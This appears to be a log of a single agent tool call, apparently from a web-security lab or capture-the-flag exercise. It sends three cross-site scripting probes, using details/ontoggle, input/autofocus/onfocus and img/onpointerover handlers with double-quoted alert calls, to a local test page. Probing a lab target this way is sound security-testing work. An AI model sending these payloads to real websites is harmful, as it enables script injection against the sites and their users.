# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"p_details_toggle_dq","params":{"identifier":"p_details_toggle_dq","max-body-size":2048,"query":{"name":"\u003cdetails open ontoggle=alert(\"XSS\")\u003e"},"timeout":20,"url":"http://127.0.0.1:33052/page"},"reason":"双引号版 ontoggle 自动触发","tool_name":"do_http_request"},{"identifier":"p_focus_dq","params":{"identifier":"p_focus_dq","max-body-size":2048,"query":{"name":"\u003cinput autofocus onfocus=alert(\"XSS\")\u003e"},"timeout":20,"url":"http://127.0.0.1:33052/page"},"reason":"双引号版 autofocus/onfocus 自动触发","tool_name":"do_http_request"},{"identifier":"p_pointerover_dq","params":{"identifier":"p_pointerover_dq","max-body-size":2048,"query":{"name":"\u003cimg src=x onpointerover=alert(\"XSS\")\u003e"},"timeout":20,"url":"http://127.0.0.1:33052/page"},"reason":"双引号版 onpointerover","tool_name":"do_http_request"}],"identifier":"probe_double_quote_payloads"}
```

